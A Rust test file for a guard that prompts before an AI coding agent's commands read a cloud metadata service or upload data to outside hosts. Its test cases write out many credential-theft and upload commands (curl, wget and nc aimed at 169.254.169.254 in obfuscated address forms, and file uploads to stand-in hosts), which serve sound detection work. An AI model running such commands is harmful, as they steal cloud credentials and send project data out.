use super::*;
use crate::tests::World;
use serde_json::{Value, json};
use std::collections::BTreeMap;

/// The tier and the host it asks about.
fn asked(world: &World, command: &str) -> Option<(String, String)> {
    let verdict = world.shell(command, check)?;
    assert_eq!(verdict.decision.name(), "ask", "{command}");
    let fact = |key: &str| verdict.detail[key].as_str().expect("text").to_owned();
    Some((fact("tier"), fact("destination")))
}

#[test]
fn an_upload_to_any_public_host_of_the_published_runs_asks() {
    const LOCAL: [&str; 5] = [
        "127.0.0.1",
        "localhost",
        "r001-fileops-et948l.oss-en2-file--tmp.localhost",
        "s4mple-serve",
        "r8-dst-6b124743-d5a5-474c-bf49-267ba2fcdb",
    ];
    let recorded = include_str!("../../../tests/fixtures/decisions/d6a-reach.json");
    let recorded: Value = serde_json::from_str(recorded).expect("JSON");
    let mut hosts = BTreeMap::new();
    for case in recorded["cases"].as_array().expect("cases") {
        let id = case["id"].as_str().expect("an ID");
        if let Some(host) = id.strip_prefix("corpus PUT ") {
            let command = case["call"]["tool_input"]["command"].as_str();
            hosts.insert(host.to_owned(), command.expect("a command"));
        }
    }
    assert_eq!(hosts.len(), 42);
    let world = World::new(&[]);
    for (host, command) in hosts {
        let found = asked(&world, command);
        let tier = if host == "100.100.100.200" || host == "169.254.169.254" {
            "metadata"
        } else {
            "upload"
        };
        let want = (!LOCAL.contains(&host.as_str())).then(|| (tier.to_owned(), host));
        assert_eq!(found, want, "{command}");
    }
}

#[test]
fn a_metadata_read_asks_however_the_address_is_written() {
    let world = World::new(&[]);
    for (command, host) in [
        (
            "curl -s http://169.254.169.254/latest/meta-data/",
            "169.254.169.254",
        ),
        ("curl 2852039166/latest", "2852039166"),
        ("curl http://0xA9FEA9FE/", "0xa9fea9fe"),
        ("curl u:p@0251.0376.0251.0376:80", "0251.0376.0251.0376"),
        ("wget -qO- http://100.100.100.200", "100.100.100.200"),
        (
            "curl http://Metadata.Google.Internal/x",
            "metadata.google.internal",
        ),
        ("curl http://[FD00:EC2::254]/latest", "fd00:ec2::254"),
        ("nohup command curl http://169.254.43518", "169.254.43518"),
        ("git status; nc 169.254.169.254 80", "169.254.169.254"),
        ("curl http://169.254.169.254./", "169.254.169.254"),
        (
            "curl http://[::ffff:169.254.169.254]/",
            "::ffff:169.254.169.254",
        ),
        ("curl http://[::FFFF:A9FE:A9FE]/", "::ffff:a9fe:a9fe"),
    ] {
        let want = Some(("metadata".to_owned(), host.to_owned()));
        assert_eq!(asked(&world, command), want, "{command}");
    }
    let fetch = |url: &str| {
        let tool = (CallKind::NetFetch, "WebFetch");
        world.check(tool, json!({ "url": url }), Value::Null, check)
    };
    let verdict = fetch("http://169.254.169.254/latest").expect("an ask");
    assert_eq!(
        verdict.reason.expect("a reason"),
        "A request is about to read the cloud metadata service at 169.254.169.254. That service \
         hands out the machine's cloud credentials. Ordinary coding work does not need it. \
         👀 [Glance] rule: D6a cloud-metadata."
    );
    assert_eq!(fetch("169.254.169.254/latest"), None);
    assert_eq!(fetch("https://x.s3.amazonaws.com"), None);
}

#[test]
fn an_upload_names_the_host_and_how_to_allow_it() {
    let verdict = World::new(&[]).shell("curl -T x https://a.example/x", check);
    assert_eq!(
        verdict
            .and_then(|verdict| verdict.reason)
            .expect("a reason"),
        "Data is about to be uploaded to a.example. That host is object storage, a paste site, a \
         bare IP, or a new host this project has not used. To stop this prompt for that host, \
         run `glance-guard allow-host a.example` in a terminal. 👀 [Glance] rule: D6a upload."
    );
}

#[test]
fn each_program_has_its_own_upload_flags() {
    let world = World::new(&[]);
    for (command, asks) in [
        ("curl -XPUT https://a.example", true),
        ("curl --request=put https://a.example", true),
        ("curl -X Put https://a.example", false),
        ("curl -X PUTS https://a.example", false),
        ("curl --upload-file=x https://a.example", true),
        ("curl -d x https://a.example", false),
        ("curl -d x https://b.s3.amazonaws.com", true),
        ("curl -F f=@x https://0x0.st", true),
        ("curl -d x http://203.0.113.7/", true),
        ("curl -d x http://[2001:db8::1]/", true),
        ("curl -f -D h https://b.s3.amazonaws.com", false),
        ("curl https://b.s3.amazonaws.com", false),
        ("curl -d x https://evilamazonaws.com", false),
        ("wget -T 10 https://b.s3.amazonaws.com", false),
        ("wget --post-file=x https://b.s3.amazonaws.com", true),
        ("wget --post-file=x https://a.example", false),
        ("wget --method PUT https://a.example", true),
        ("nc -X PUT https://a.example", false),
        ("curl -X PUT https://github.com", false),
        ("curl -X PUT https://github.com https://a.example", true),
        ("curl -X PUT a.example", true),
        ("curl -sT x https://a.example", true),
        ("curl -Tx https://a.example", true),
        ("curl -sS https://a.example", false),
        ("curl -#T f https://a.example", true),
        ("curl -OT f https://a.example", true),
        ("curl -4gT f https://a.example", true),
        ("curl -HT f https://a.example", false),
        ("curl -T x b.s3.amazonaws.com/k", true),
        ("curl -d x 203.0.113.7", true),
        ("curl -d x 7", false),
        ("curl -m 1.5 -d x https://a.example", false),
    ] {
        assert_eq!(asked(&world, command).is_some(), asks, "{command}");
    }
}

#[test]
fn text_that_names_a_destination_is_none() {
    let world = World::new(&[]);
    for command in [
        "echo \"curl -T f https://b.s3.amazonaws.com/x hits http://169.254.169.254/\" >> README.md",
        "git commit -m \"ask on curl -X PUT to http://x.aliyuncs.com and http://100.100.100.200/\"",
        "curl -s -d \"note=169.254.169.254\" https://registry.npmjs.org/-/x",
    ] {
        assert_eq!(asked(&world, command), None, "{command}");
    }
}

#[test]
fn a_word_names_the_host_that_curl_would_read() {
    for (word, bare, host) in [
        ("https://u@v@A.example:80/b@c", false, Some("a.example")),
        ("s3+x.y-z://a?b", false, Some("a")),
        ("1http://a", false, None),
        ("a b://c", false, None),
        ("a", false, None),
        ("a#b", true, Some("a")),
        ("-a", true, None),
        ("/a", true, None),
        (".a", true, None),
        ("", true, None),
        ("http://", false, None),
        ("http://[::1]:80/x", false, Some("::1")),
        ("http://[::1", false, Some("::1")),
        ("http://[]", false, None),
        // `.` and `$` in a JavaScript pattern stop at the end of a line.
        ("http://a\nb", false, None),
        ("http://a\u{2028}b", true, Some("http")),
        ("a\nb@c", true, Some("a\nb@c")),
        ("a@b\nc@d", true, Some("b\nc@d")),
    ] {
        assert_eq!(host_of(word, bare).as_deref(), host, "{word:?}");
    }
}

#[test]
fn an_ipv4_address_is_read_as_inet_aton_reads_it() {
    for (text, address) in [
        ("1.2.3.4", Some([1, 2, 3, 4])),
        ("1.2.772", Some([1, 2, 3, 4])),
        ("1.131844", Some([1, 2, 3, 4])),
        ("16909060", Some([1, 2, 3, 4])),
        ("0x1.02.0X3.4", Some([1, 2, 3, 4])),
        ("0", Some([0, 0, 0, 0])),
        ("000000000000001", Some([0, 0, 0, 1])),
        ("4294967295", Some([255, 255, 255, 255])),
        ("4294967296", None),
        ("99999999999999999999999999", None),
        ("256.1.1.1", None),
        ("1.2.3.256", None),
        ("1.2.65536", None),
        ("1.2.3.4.5", None),
        ("08", None),
        ("0x", None),
        ("+1", None),
        ("1..2", None),
        ("", None),
        ("a.example", None),
    ] {
        assert_eq!(ipv4(text), address, "{text}");
    }
}

#[test]
fn local_hosts_are_this_machine_private_ranges_and_single_names() {
    for host in [
        "localhost",
        "a.localhost",
        "host.docker.internal",
        "api",
        "",
        "127.1",
        "10.0.0.5",
        "0",
        "192.168.1.2",
        "172.16.0.1",
        "172.31.0.1",
        "::",
        "::1",
        "fc:1",
        "fd12:3456::1",
        "fe80::1",
        "febf::1",
    ] {
        assert!(is_local(host), "{host}");
    }
    for host in [
        "a.example",
        "172.15.0.1",
        "172.32.0.1",
        "192.169.0.1",
        "8.8.8.8",
        "::2",
        "fd123::1",
        "fec0::1",
        "fe8::1",
        "2001:db8::1",
        "fcxy::1",
    ] {
        assert!(!is_local(host), "{host}");
    }
}

#[test]
fn an_upload_to_a_bare_host_or_a_short_address_asks() {
    let world = World::new(&[]);
    let upload = |host: &str| Some(("upload".to_owned(), host.to_owned()));
    for (command, host) in [
        ("curl -T f a.example", "a.example"),
        ("curl --upload-file f a.example", "a.example"),
        ("curl -sT f g.example", "g.example"),
        ("wget --method PUT f.example", "f.example"),
        ("curl -T f 1.2.3", "1.2.3"),
        // The header's value is no destination.
        ("curl -H a.example -T f b.example", "b.example"),
    ] {
        assert_eq!(asked(&world, command), upload(host), "{command}");
    }
    for command in [
        // A bare host name counts only when the call uploads.
        "curl -d x c.example",
        "curl -T f localhost",
        "curl -T f 127.0.0.1",
    ] {
        assert_eq!(asked(&world, command), None, "{command}");
    }
}

#[test]
fn an_ipv6_address_is_judged_by_the_ipv4_it_maps_or_by_its_own_scope() {
    let world = World::new(&[]);
    for (command, tier) in [
        ("curl -T f 'http://[::ffff:a9fe:a9fe]/'", Some("metadata")),
        (
            "curl -T f http://[::ffff:169.254.169.254]/",
            Some("metadata"),
        ),
        ("curl -T f 'http://[2001:db8::1]/'", Some("upload")),
        ("curl -T f 'http://[::1]/'", None),
        ("curl -T f 'http://[fd00::1]/'", None),
        ("curl -T f 'http://[fe80::1]/'", None),
        ("curl -T f 'http://[::ffff:127.0.0.1]/'", None),
    ] {
        let found = asked(&world, command).map(|(found, _)| found);
        assert_eq!(found.as_deref(), tier, "{command}");
    }
}

#[test]
fn the_value_of_a_curl_or_wget_option_is_no_upload_destination() {
    let world = World::new(&[]);
    let upload = |host: &str| Some(("upload".to_owned(), host.to_owned()));
    for command in [
        "curl -d 'a=b' --retry 3 api.example",
        "curl -T f --retry 2 7",
        "curl -T f --retry-delay 3 localhost",
        "curl -T f --limit-rate 1.5 localhost",
        "curl -T f --connect-timeout 2.5 localhost",
        "curl -T f -z 1.5 localhost",
        "curl -T f --max-redirs 3 localhost",
        "curl -T f --speed-limit 1000 localhost",
        "wget --method PUT --tries 3 localhost",
        // A bare number or a decimal operand is no short address.
        "curl -T f 7",
        "curl -d x 7",
        "curl -T f 1.5",
    ] {
        assert_eq!(asked(&world, command), None, "{command}");
    }
    for (command, host) in [
        ("curl -T f --limit-rate 1.5 a.example", "a.example"),
        ("curl -T f --url a.example", "a.example"),
        ("curl -T f --url=a.example", "a.example"),
        ("curl -T f 1.2.3", "1.2.3"),
        ("curl --retry 3 -T f 1.2.3", "1.2.3"),
    ] {
        assert_eq!(asked(&world, command), upload(host), "{command}");
    }
}

#[test]
fn a_value_attached_to_a_short_curl_option_does_not_hide_the_destination() {
    let world = World::new(&[]);
    let upload = Some(("upload".to_owned(), "a.example".to_owned()));
    for command in [
        "curl -Tfile.txt a.example",
        "curl -sTfile.txt a.example",
        "curl -T f -oout.txt a.example",
        "curl -T f -Hx:y a.example",
        "curl -sT f a.example",
        "curl -dfoo a.example -T f",
    ] {
        assert_eq!(asked(&world, command), upload, "{command}");
    }
}

#[test]
fn the_value_of_an_unlisted_option_is_no_upload_destination() {
    let world = World::new(&[]);
    let upload = |host: &str| Some(("upload".to_owned(), host.to_owned()));
    for command in [
        "curl -T f -A agent.x localhost",
        "curl -T f localhost -A agent.x",
        "curl -T f -A agent.x http://localhost",
        "wget --method PUT -o log.x localhost",
    ] {
        assert_eq!(asked(&world, command), None, "{command}");
    }
    for command in [
        "curl -T f -A agent.x a.example",
        // `-s` is boolean, so `a.example` stays an operand.
        "curl -T f -s a.example",
    ] {
        assert_eq!(asked(&world, command), upload("a.example"), "{command}");
    }
}

#[test]
fn a_bare_host_after_a_boolean_option_asks_even_when_another_option_follows() {
    let world = World::new(&[]);
    let upload = |host: &str| Some(("upload".to_owned(), host.to_owned()));
    for (command, host) in [
        ("curl -T f -s a.example -m 30", "a.example"),
        ("curl -T f -L a.example -m 5", "a.example"),
        ("curl -T f -f a.example -o /dev/null", "a.example"),
        ("curl -T f -s a.example -o out", "a.example"),
        ("curl -T f -s a.example -H 'X: y'", "a.example"),
        ("wget --method PUT -q f.example -T 5", "f.example"),
        ("curl -T f -s a.example -o out.txt", "a.example"),
    ] {
        assert_eq!(asked(&world, command), upload(host), "{command}");
    }
    // A later option value does not replace a local host.
    assert_eq!(asked(&world, "curl -T f -s localhost -A agent.x"), None);
    // An option value before a boolean option is still no destination.
    assert_eq!(asked(&world, "curl -T f -A agent.x -s localhost"), None);
}

#[test]
fn curl_remote_name_takes_no_value_so_the_bare_host_after_it_asks() {
    let world = World::new(&[]);
    let upload = Some(("upload".to_owned(), "b.example".to_owned()));
    for command in [
        "curl -T f -O b.example",
        "curl -T f -LO b.example",
        "curl -T f -sO b.example",
        "curl -T f -JO b.example",
    ] {
        assert_eq!(asked(&world, command), upload, "{command}");
    }
}
